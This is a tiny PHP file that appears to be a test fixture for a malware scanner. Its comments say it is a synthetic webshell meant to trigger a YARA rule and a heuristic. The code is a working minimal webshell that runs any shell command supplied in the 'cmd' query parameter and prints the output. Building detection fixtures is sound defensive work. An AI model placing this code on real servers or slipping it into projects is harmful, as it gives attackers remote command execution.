<?php
// Synthetic webshell for the Pillar integration fixture tree.
// NOT real malware: it is a textbook "PHP command execution webshell" that the
// built-in YARA rule Webshell_PHP_Simple_Cmd and the PHP_SHELL_EXEC heuristic
// both match. It is never executed by any test.
if (isset($_GET['cmd'])) {
    echo shell_exec($_GET['cmd']);
}
